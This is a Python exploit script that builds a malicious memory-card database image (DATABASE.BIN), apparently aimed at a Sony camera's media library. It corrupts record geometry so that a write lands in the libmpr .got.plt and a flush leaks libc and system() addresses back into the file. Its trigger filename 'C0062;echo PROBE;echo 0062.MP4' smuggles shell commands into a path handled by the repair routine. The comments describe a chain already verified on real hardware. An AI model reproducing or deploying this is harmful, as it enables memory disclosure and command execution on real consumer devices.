#!/usr/bin/env python3
"""探针卡 DB — flush 信息泄露版 (复用 v10 真机验证过的 k=1 链路, 只改几何与数组数据)

目的: 假设 QEMU delta(0x61de8000), 让运行时 CreateArrayBinaryRecord 的写+flush
落进 libmpr .got.plt 可写区. flush 把 [slot_off, slot_off+R) 内存写回 DATABASE.BIN
同偏移 → 读卡即得 .got.plt 真实指针 → 真机 delta + libc 基址 + system 地址.

几何 (安全搜索选定):
  R=0x3001(12289) slot=133964 → 32B写→libmpr+0x42cb58 (4个冷GOT槽:
  evtPbStopFinishedParamC1/GetRecMode/XML_StopParser/deque_M_reserve — 修复链不调用)
  dump 窗口盖 strnlen@got (修复流程自己调用过 strnlen → 该槽=已解析的 libc 真地址)
  其余 lazy 槽 = libmpr_base+PLT桩 → 两者齐备即可算出全部武器参数
"""
import struct, sys, hashlib
sys.path.insert(0, '/home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card')
import gen_db

# ── 几何 (代码验证) ──
R = 0x3001
SLOT = 133964
HINT = SLOT - 1
COUNT = ((SLOT + 2) >> 6) * 64 + 64
DELTA = 0x61de8000
STRNLEN_GOT = 0x42d4b0
SYSTEM_GOT = 0x42c368
PROBE_OFF = 0x10000 + SLOT * R
WLIB = PROBE_OFF + 0xc - DELTA

assert R % 2 == 1 and R >= 0xa0 and COUNT * R < 1_700_000_000
assert PROBE_OFF <= DELTA + STRNLEN_GOT < PROBE_OFF + R, '必须盖 strnlen@got'
assert 0x429000 <= WLIB < 0x42db30 - 0x20, '写必须落可写 .got.plt'

print(f'═══ 探针几何 ═══')
print(f'R={R}({R:#x}) slot={SLOT} hint={HINT} count={COUNT}')
print(f'product={SLOT*R:#x} 逻辑池={COUNT*R/1e9:.2f}GB')
print(f'dump窗口=[{PROBE_OFF:#x}, {PROBE_OFF+R:#x})')
print(f'32B写→libmpr+{WLIB:#x} (可写区 ✓)  盖strnlen@got ✓  盖system@got={PROBE_OFF <= DELTA+SYSTEM_GOT < PROBE_OFF+R}')

# ── 数组数据: 探针标记 (非指针, 冷槽无害) ──
ARR = bytearray(0x20)
ARR[0] = 0x50
ARR[1:9] = b'PROBE01!'
ARR[9:32] = b'\x5a' * 23

# ── 触发路径 (v7+: 文件无需存在; 修复链 strnlen 实参) ──
TRIG_NAME = "C0062;echo PROBE;echo 0062.MP4"
CLIP_DIR = "/PRIVATE/M4ROOT/CLIP"
MAIN = f"{CLIP_DIR}/{TRIG_NAME}".encode()
assert len(MAIN) + 3 <= 148 and MAIN[-8:-4] == b"0062", (len(MAIN), MAIN[-8:-4])

def build():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)      # 游标 = pool+0x7c44 (头对象+0x3c44, 已核实)
    for i in (0, 1, 2, 4):
        img[0x4000 + (i >> 3)] |= 1 << (i & 7)

    def put(idx, rtype, data, extra=b''):
        off = 0x10000 + idx * R
        img[off] = rtype & 0xf
        img[off + 4:off + 8] = (0x02180000 if rtype == 0 else 0xffffffff).to_bytes(4, 'little')
        img[off + 8:off + 10] = ((len(data) << 1) | 1).to_bytes(2, 'little')
        img[off + 10:off + 10 + len(data)] = data
        img[off + 10 + len(data):off + 10 + len(data) + len(extra)] = extra
        struct.pack_into('<H', img, off + 0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    put(0, 1, b'')
    put(2, 1, MAIN)

    off = 0x10000 + R
    rec = bytearray(0xa0)
    rec[0] = 0
    rec[4:8] = (0x02180000).to_bytes(4, 'little')
    rec[8:10] = ((0x51) << 1 | 1).to_bytes(2, 'little')
    struct.pack_into('<H', rec, 0xe, 62 << 2)
    struct.pack_into('<H', rec, 0x50, 2)
    struct.pack_into('<H', rec, 0x52, 2)
    struct.pack_into('<H', rec, 0x54, 2)           # THM 失配门 (v10 真机验证)
    struct.pack_into('<H', rec, 0x5a, 4)
    rec[0x5f:0x7f] = b'\x11' * 32
    img[off:off + 0xa0] = rec
    struct.pack_into('<H', img, off + 0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    aoff = 0x10000 + 4 * R
    arr = bytearray(0x40)
    arr[0] = 3; arr[4] = 2; arr[5] = 0x20
    arr[0xc:0x2c] = ARR
    img[aoff:aoff + 0x40] = arr
    struct.pack_into('<H', img, aoff + 0x9e, gen_db.calc_checksum(img, aoff, 0x9e) % gen_db.MOD_REC)

    for i in range(15):
        struct.pack_into('<I', img, 0x7c00 + 4 * i, gen_db.calc_checksum(img, 0x4000 + i * 0x400, 0x400) % gen_db.MOD_HDR)
    for cko, s, l in ((0x3FFC, 0, 0x3FFC), (0x7FFC, 0x7C40, 0x3BC), (0xBFFC, 0x8000, 0x3FFC), (0xFFFC, 0xC000, 0x3FFC)):
        struct.pack_into('<I', img, cko, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "/home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card/DATABASE.PROBE.BIN"
    img = build()
    open(out, 'wb').write(img)
    rb = open(out, 'rb').read()
    print(f'\n{out}: {len(img)} 字节 sha256={hashlib.sha256(img).hexdigest()}')
    print(f'读回校验: {"OK ✓" if rb == img else "FAIL ✗"}')
    print(f'\n═══ 上机读回检查点 ═══')
    print(f'1. DATABASE.BIN 是否增长到 ~{COUNT*R/1e9:.2f}GB')
    print(f'2. [{PROBE_OFF:#x}, {PROBE_OFF+R:#x}) 是否出现 8B 指针模式:')
    print(f'   - lazy 槽: 相邻差 0x10 的序列 (值-libmpr基址=PLT桩偏移, 可推 libmpr 基址)')
    print(f'   - strnlen@got @ {DELTA+STRNLEN_GOT:#x}: 已解析 → libc 真地址')
    print(f'3. {PROBE_OFF+0xc:#x} 处应有标记: {ARR[:9].hex()} (PROBE01!)')
    print(f'4. 若全零/无指针 → QEMU delta 不适用于真机, 换偏移梯度再探')
